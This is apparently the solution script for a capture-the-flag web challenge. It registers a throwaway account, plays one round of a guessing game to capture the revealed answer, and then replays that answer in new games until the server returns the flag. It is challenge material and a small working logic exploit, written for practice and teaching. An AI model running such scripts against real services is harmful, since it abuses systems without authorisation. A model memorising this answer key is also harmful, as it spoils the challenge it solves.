import hashlib
import random
import re
import string
import sys

import requests
from bs4 import BeautifulSoup

# To print in different colors in the terminal
RED = "\033[91m"
GREEN = "\033[92m"
ENDC = "\033[0m"


def random_string(length=8):
    characters = string.ascii_letters + string.digits
    return "".join(random.choice(characters) for _ in range(length))


def md5_hash_password(input_string):
    combined_string = input_string + "c0rg0"
    return hashlib.md5(combined_string.encode("utf-8")).hexdigest()


def setup_new_user():
    username = random_string()
    password = md5_hash_password(username)
    return username, password


def register(session, url):
    username, password = setup_new_user()
    reg_params = {
        "username": username,
        "password": password,
        "confirm": password,
        "submit": "Register",
    }
    response = session.post(url + "/register", data=reg_params)
    return response, username, password


def check_registration_result(response):
    if response.status_code != 200:
        print(RED + "Registration did not return 200. Problem with server." + ENDC)
        sys.exit(1)
    soup = BeautifulSoup(response.text, "html.parser")
    error_ul = soup.find("ul", class_="error")
    if not error_ul:
        return True
    error_item = error_ul.find("li")
    error_message = error_item.text.strip() if error_item else "Unknown registration error."
    print(RED + f"Registration error: {error_message}" + ENDC)
    return False


def login(session, url, username, password):
    login_params = {"username": username, "password": password, "submit": "Login"}
    response = session.post(url + "/login", data=login_params, allow_redirects=False)
    if response.status_code not in (200, 302, 303):
        print(RED + f"Login failed for user: {username}. Problem with the server?" + ENDC)
        sys.exit(1)
    if response.is_redirect:
        location = response.headers.get("Location", "/home")
        if location.startswith("/"):
            location = url + location
        session.get(location)
    print(GREEN + f"Successfully logged in as user: {username}" + ENDC)


def home(session, url):
    response = session.get(url + "/home")
    if response.status_code != 200:
        print(RED + "Could not fetch homepage, likely problem with server." + ENDC)
        sys.exit(1)
    return response


def start_new_game(session, url):
    response = session.get(url + "/new-game", allow_redirects=True)
    if response.status_code not in (200, 302, 303):
        print(RED + f"Could not start a new game, status {response.status_code}." + ENDC)
        sys.exit(1)


def submit_guess(session, url, character_name):
    response = session.get(url + "/guess", params={"guess": character_name})
    if response.status_code != 200:
        print(RED + f"Guess request failed with status {response.status_code}." + ENDC)
        sys.exit(1)


def extract_flag(html_response):
    soup = BeautifulSoup(html_response, "html.parser")
    flag_div = soup.find("div", class_="flag")
    if not flag_div:
        return None
    flag_text = flag_div.get_text(strip=True)
    return flag_text or None


def extract_revealed_name(html_response):
    soup = BeautifulSoup(html_response, "html.parser")
    reveal_div = soup.find("div", class_="reveal")
    if not reveal_div:
        return None
    strong = reveal_div.find("strong")
    if not strong:
        return None
    reveal_text = strong.get_text(strip=True)
    # server prints "<name> from <show>"
    match = re.match(r"^(.*?)\s+from\s+.+$", reveal_text)
    if match:
        return match.group(1).strip()
    return reveal_text.strip() if reveal_text else None


def main():
    if len(sys.argv) != 2:
        print("Please specify challenge URL")
        print("python3 solution.py <challenge-url>")
        print("E.g, python3 solution.py http://127.0.0.1:8000")
        sys.exit(1)

    url = sys.argv[1].rstrip("/")
    with requests.Session() as session:
        while True:
            response, username, password = register(session, url)
            if check_registration_result(response):
                print(GREEN + f"Successfully registered user: {username}" + ENDC)
                break
            print(RED + "Retrying registration" + ENDC)

        login(session, url, username, password)
        home(session, url)  # initialize first game

        # Play exactly one round, then harvest the revealed answer from /home.
        first_guess = "definitely_not_a_real_character_" + random_string(6)
        print(GREEN + "Playing first round to extract revealed answer." + ENDC)
        submit_guess(session, url, first_guess)
        first_round_page = home(session, url)
        revealed_name = extract_revealed_name(first_round_page.text)
        if not revealed_name:
            print(RED + "Could not extract revealed answer from /home." + ENDC)
            sys.exit(1)
        print(GREEN + f"Revealed character to reuse: {revealed_name}" + ENDC)

        attempt = 0
        while True:
            attempt += 1
            start_new_game(session, url)
            print(GREEN + f"Attempt {attempt}: guessing {revealed_name}" + ENDC)
            submit_guess(session, url, revealed_name)
            round_page = home(session, url)
            flag_text = extract_flag(round_page.text)
            if flag_text:
                print(GREEN + f"Here is the flag: {flag_text}" + ENDC)
                return


if __name__ == "__main__":
    main()
